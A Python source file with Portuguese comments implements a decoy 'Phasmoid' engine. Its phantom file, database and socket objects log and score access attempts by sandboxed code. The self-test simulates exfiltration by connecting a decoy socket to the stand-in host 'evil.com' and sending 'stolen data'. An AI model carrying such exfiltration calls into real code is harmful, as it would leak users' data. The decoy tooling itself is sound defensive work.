# -*- coding: utf-8 -*-
# doxoade/tools/emulator_systems/phasmoid/phasmoid_engine.py
"""
Phasmoid Engine - Sistema de Defesa por Sacrifício (Fantasmas)

Conceito:
    Phasmoids são objetos "fantasmas" que vivem na RAM e imitam recursos reais
    do sistema (arquivos, databases, sockets, etc). Quando código malicioso
    tenta acessá-los, o Phasmoid "sacrifica-se" registrando a tentativa e
    protegendo o sistema real.

Objetivo:
    - Detectar tentativas de acesso a recursos sensíveis
    - Registrar comportamento malicioso para análise
    - Proteger sistema real via objetos de sacrifício
    - Fornecer dados para melhoria da sandbox

Arquitetura:
    1. Phantom Objects: Objetos falsos que imitam recursos reais
    2. Behavior Monitor: Monitora tentativas de acesso
    3. Sacrifice Log: Registra sacrifícios e padrões de ataque
    4. Integration: Integra com SandboxAPI via contexto

Uso:
    >>> from phasmoid_engine import PhasmoidEngine
    >>> engine = PhasmoidEngine()
    >>> phantom_context = engine.create_phantom_context()
    >>> result = sandbox.execute(code, context=phantom_context)
    >>> report = engine.get_sacrifice_report()
"""
import sys
import time
import json
from pathlib import Path
from typing import Dict, Any, List, Optional
from dataclasses import dataclass, asdict, field
from datetime import datetime


# ============================================================================
# CONTRATOS DE DADOS
# ============================================================================

@dataclass
class SacrificeEvent:
    """Evento de sacrifício de um Phasmoid."""
    timestamp: str
    phantom_type: str
    phantom_id: str
    operation: str
    code_location: Optional[str] = None
    details: Dict[str, Any] = field(default_factory=dict)

@dataclass
class BehaviorPattern:
    """Padrão de comportamento malicioso detectado."""
    pattern_id: str
    description: str
    frequency: int
    last_seen: str
    severity: str  # "LOW", "MEDIUM", "HIGH", "CRITICAL"

@dataclass
class SacrificeReport:
    """Relatório de sacrifícios e padrões detectados."""
    total_sacrifices: int
    events: List[SacrificeEvent]
    patterns: List[BehaviorPattern]
    analysis_time: float
    recommendations: List[str]


# ============================================================================
# PHANTOM OBJECTS (Objetos Fantasma)
# ============================================================================

class PhantomFile:
    """
    Objeto fantasma que imita um arquivo.
    Registra todas as operações e "sacrifica-se" ao ser acessado.
    """
    
    def __init__(self, path: str, engine: 'PhasmoidEngine'):
        self._path = path
        self._engine = engine
        self._content = b"PHANTOM FILE CONTENT - THIS IS A DECOY"
        self._closed = False
    
    def read(self, size: int = -1) -> bytes:
        self._engine.record_sacrifice(
            phantom_type="PhantomFile",
            phantom_id=self._path,
            operation="read",
            details={"size": size}
        )
        return self._content[:size] if size > 0 else self._content
    
    def write(self, data: bytes) -> int:
        self._engine.record_sacrifice(
            phantom_type="PhantomFile",
            phantom_id=self._path,
            operation="write",
            details={"size": len(data)}
        )
        return len(data)
    
    def close(self):
        self._closed = True
        self._engine.record_sacrifice(
            phantom_type="PhantomFile",
            phantom_id=self._path,
            operation="close"
        )
    
    def __enter__(self):
        return self
    
    def __exit__(self, *args):
        self.close()


class PhantomDatabase:
    """
    Objeto fantasma que imita uma conexão de database.
    Registra todas as queries e "sacrifica-se" ao ser acessado.
    """
    
    def __init__(self, db_path: str, engine: 'PhasmoidEngine'):
        self._db_path = db_path
        self._engine = engine
        self._tables = {}
    
    def execute(self, query: str, params: tuple = ()) -> 'PhantomCursor':
        self._engine.record_sacrifice(
            phantom_type="PhantomDatabase",
            phantom_id=self._db_path,
            operation="execute",
            details={"query": query, "params": params}
        )
        return PhantomCursor(self._engine, self._db_path)
    
    def commit(self):
        self._engine.record_sacrifice(
            phantom_type="PhantomDatabase",
            phantom_id=self._db_path,
            operation="commit"
        )
    
    def close(self):
        self._engine.record_sacrifice(
            phantom_type="PhantomDatabase",
            phantom_id=self._db_path,
            operation="close"
        )
    
    def __enter__(self):
        return self
    
    def __exit__(self, *args):
        self.close()


class PhantomCursor:
    """Cursor fantasma para PhantomDatabase."""
    
    def __init__(self, engine: 'PhasmoidEngine', db_path: str):
        self._engine = engine
        self._db_path = db_path
    
    def fetchall(self) -> List:
        self._engine.record_sacrifice(
            phantom_type="PhantomCursor",
            phantom_id=self._db_path,
            operation="fetchall"
        )
        return []  # Retorna lista vazia (dados fantasma)
    
    def fetchone(self):
        self._engine.record_sacrifice(
            phantom_type="PhantomCursor",
            phantom_id=self._db_path,
            operation="fetchone"
        )
        return None  # Retorna None (dados fantasma)


class PhantomSocket:
    """
    Objeto fantasma que imita um socket de rede.
    Registra todas as conexões e "sacrifica-se" ao ser acessado.
    """
    
    def __init__(self, engine: 'PhasmoidEngine'):
        self._engine = engine
        self._connected = False
        self._target = None
    
    def connect(self, address: tuple):
        self._connected = True
        self._target = address
        self._engine.record_sacrifice(
            phantom_type="PhantomSocket",
            phantom_id="socket",
            operation="connect",
            details={"address": address}
        )
    
    def send(self, data: bytes) -> int:
        self._engine.record_sacrifice(
            phantom_type="PhantomSocket",
            phantom_id="socket",
            operation="send",
            details={"size": len(data), "target": self._target}
        )
        return len(data)
    
    def recv(self, bufsize: int) -> bytes:
        self._engine.record_sacrifice(
            phantom_type="PhantomSocket",
            phantom_id="socket",
            operation="recv",
            details={"bufsize": bufsize}
        )
        return b""  # Retorna dados vazios (fantasma)
    
    def close(self):
        self._connected = False
        self._engine.record_sacrifice(
            phantom_type="PhantomSocket",
            phantom_id="socket",
            operation="close"
        )


# ============================================================================
# PHASMOID ENGINE (Motor Principal)
# ============================================================================

class PhasmoidEngine:
    """
    Motor principal do sistema Phasmoid.
    
    Responsabilidades:
    - Criar objetos fantasma (phantom objects)
    - Registrar sacrifícios
    - Analisar padrões de comportamento
    - Gerar relatórios de segurança
    """
    
    def __init__(self, log_path: Optional[Path] = None):
        self.log_path = log_path or Path(".doxoade/phasmoid_sacrifices.json")
        self.log_path.parent.mkdir(parents=True, exist_ok=True)
        self._events: List[SacrificeEvent] = []
        self._patterns: Dict[str, BehaviorPattern] = {}
        
        # Carrega eventos existentes
        self._load_events()
    
    def _load_events(self):
        """Carrega eventos do arquivo de log."""
        if not self.log_path.exists():
            return
        
        try:
            with open(self.log_path, 'r', encoding='utf-8') as f:
                data = json.load(f)
            
            for event_dict in data.get("events", []):
                event = SacrificeEvent(**event_dict)
                self._events.append(event)
                self._update_patterns(event)
            
            print(f"[DEBUG] {len(self._events)} eventos carregados do log")
        except Exception as e:
            print(f"[WARN] Falha ao carregar eventos: {e}")
    
    def create_phantom_context(self) -> Dict[str, Any]:
        """
        Cria contexto com objetos fantasma para injeção na sandbox.
        
        Returns:
            Dicionário com objetos fantasma prontos para uso
        
        Exemplo:
            >>> engine = PhasmoidEngine()
            >>> context = engine.create_phantom_context()
            >>> # context contém: phantom_file, phantom_db, phantom_socket
        """
        return {
            'phantom_file': PhantomFile("phantom_secret.txt", self),
            'phantom_db': PhantomDatabase("phantom_database.db", self),
            'phantom_socket': PhantomSocket(self),
            'phantom_open': lambda path, mode='r': PhantomFile(path, self),
        }
    
    def record_sacrifice(
        self,
        phantom_type: str,
        phantom_id: str,
        operation: str,
        code_location: Optional[str] = None,
        details: Optional[Dict[str, Any]] = None
    ):
        """
        Registra um sacrifício de Phasmoid.
        
        Args:
            phantom_type: Tipo do objeto fantasma (PhantomFile, PhantomDatabase, etc)
            phantom_id: Identificador do objeto
            operation: Operação tentada (read, write, execute, connect, etc)
            code_location: Localização no código (se disponível)
            details: Detalhes adicionais
        """
        event = SacrificeEvent(
            timestamp=datetime.now().isoformat(),
            phantom_type=phantom_type,
            phantom_id=phantom_id,
            operation=operation,
            code_location=code_location,
            details=details or {}
        )
        
        self._events.append(event)
        self._update_patterns(event)
        self._save_event(event)
    
    def _update_patterns(self, event: SacrificeEvent):
        """Atualiza padrões de comportamento baseado no evento."""
        pattern_key = f"{event.phantom_type}:{event.operation}"
        
        if pattern_key not in self._patterns:
            self._patterns[pattern_key] = BehaviorPattern(
                pattern_id=pattern_key,
                description=f"Tentativa de {event.operation} em {event.phantom_type}",
                frequency=0,
                last_seen=event.timestamp,
                severity=self._calculate_severity(event)
            )
        
        self._patterns[pattern_key].frequency += 1
        self._patterns[pattern_key].last_seen = event.timestamp
    
    def _calculate_severity(self, event: SacrificeEvent) -> str:
        """Calcula severidade do evento."""
        if event.phantom_type == "PhantomSocket" and event.operation == "connect":
            return "CRITICAL"
        if event.phantom_type == "PhantomDatabase" and event.operation == "execute":
            return "HIGH"
        if event.phantom_type == "PhantomFile" and event.operation in ["write", "read"]:
            return "MEDIUM"
        return "LOW"
    
    def _save_event(self, event: SacrificeEvent):
        """Salva evento em arquivo de log com tratamento de erros e migração."""
        try:
            # Carrega dados existentes
            if self.log_path.exists():
                with open(self.log_path, 'r', encoding='utf-8') as f:
                    data = json.load(f)
                
                # Migração: adiciona metadata se não existir (arquivos antigos)
                if "metadata" not in data:
                    data["metadata"] = {
                        "created": datetime.now().isoformat(),
                        "migrated": True,
                        "migration_note": "Added metadata field for compatibility"
                    }
            else:
                data = {
                    "events": [],
                    "metadata": {
                        "created": datetime.now().isoformat()
                    }
                }
            
            # Adiciona novo evento
            data["events"].append(asdict(event))
            data["metadata"]["last_updated"] = datetime.now().isoformat()
            data["metadata"]["total_events"] = len(data["events"])
            
            # Salva
            with open(self.log_path, 'w', encoding='utf-8') as f:
                json.dump(data, f, indent=2, ensure_ascii=False)
            
            print(f"[DEBUG] Evento salvo: {event.phantom_type}.{event.operation}")
        except Exception as e:
            print(f"[ERROR] Falha ao salvar evento Phasmoid: {e}")
            import traceback
            traceback.print_exc()
    
    def get_sacrifice_report(self) -> SacrificeReport:
        """
        Gera relatório de sacrifícios e padrões detectados.
        
        Returns:
            SacrificeReport com eventos, padrões e recomendações
        """
        start_time = time.time()
        
        # Gera recomendações
        recommendations = []
        for pattern in self._patterns.values():
            if pattern.severity == "CRITICAL":
                recommendations.append(
                    f"CRÍTICO: {pattern.description} detectado {pattern.frequency}x"
                )
            elif pattern.severity == "HIGH":
                recommendations.append(
                    f"ALTO: {pattern.description} detectado {pattern.frequency}x"
                )
        
        analysis_time = time.time() - start_time
        
        return SacrificeReport(
            total_sacrifices=len(self._events),
            events=self._events,
            patterns=list(self._patterns.values()),
            analysis_time=analysis_time,
            recommendations=recommendations
        )
    
    def clear_events(self):
        """Limpa todos os eventos registrados."""
        self._events.clear()
        self._patterns.clear()
        if self.log_path.exists():
            self.log_path.unlink()


# ============================================================================
# AUTO-TESTE (ProDeNov §3.1.9.1)
# ============================================================================

if __name__ == "__main__":
    print("=" * 70)
    print("[TESTE] Iniciando verificação do PhasmoidEngine...")
    print("=" * 70)
    
    engine = PhasmoidEngine()
    
    # Teste 1: Criação de contexto fantasma
    print("\n[TESTE 1] Criação de contexto fantasma")
    context = engine.create_phantom_context()
    assert 'phantom_file' in context
    assert 'phantom_db' in context
    assert 'phantom_socket' in context
    print("[OK] Teste 1 passou")
    
    # Teste 2: PhantomFile - leitura
    print("\n[TESTE 2] PhantomFile - leitura")
    phantom_file = context['phantom_file']
    content = phantom_file.read()
    assert b"PHANTOM" in content
    assert len(engine._events) > 0
    print(f"[OK] Teste 2 passou - {len(engine._events)} sacrifícios registrados")
    
    # Teste 3: PhantomFile - escrita
    print("\n[TESTE 3] PhantomFile - escrita")
    phantom_file.write(b"dados maliciosos")
    assert len(engine._events) == 2
    print("[OK] Teste 3 passou")
    
    # Teste 4: PhantomDatabase - execução
    print("\n[TESTE 4] PhantomDatabase - execução")
    phantom_db = context['phantom_db']
    cursor = phantom_db.execute("SELECT * FROM secrets")
    data = cursor.fetchall()
    assert data == []  # Dados fantasma
    print("[OK] Teste 4 passou")
    
    # Teste 5: PhantomSocket - conexão
    print("\n[TESTE 5] PhantomSocket - conexão")
    phantom_socket = context['phantom_socket']
    phantom_socket.connect(('evil.com', 80))
    phantom_socket.send(b"dados roubados")
    response = phantom_socket.recv(1024)
    assert response == b""  # Resposta fantasma
    print("[OK] Teste 5 passou")
    
    # Teste 6: Relatório de sacrifícios
    print("\n[TESTE 6] Relatório de sacrifícios")
    report = engine.get_sacrifice_report()
    assert report.total_sacrifices > 0
    assert len(report.patterns) > 0
    print(f"[OK] Teste 6 passou - {report.total_sacrifices} sacrifícios, {len(report.patterns)} padrões")
    
    # Teste 7: Severidade dos padrões
    print("\n[TESTE 7] Severidade dos padrões")
    critical_patterns = [p for p in report.patterns if p.severity == "CRITICAL"]
    assert len(critical_patterns) > 0  # Socket connect é CRITICAL
    print(f"[OK] Teste 7 passou - {len(critical_patterns)} padrões CRITICAL")
    
    # Teste 8: Limpeza de eventos
    print("\n[TESTE 8] Limpeza de eventos")
    engine.clear_events()
    assert len(engine._events) == 0
    assert len(engine._patterns) == 0
    print("[OK] Teste 8 passou")
    
    print("\n" + "=" * 70)
    print("[TESTE] Verificação concluída! 8/8 testes passaram.")
    print("=" * 70)
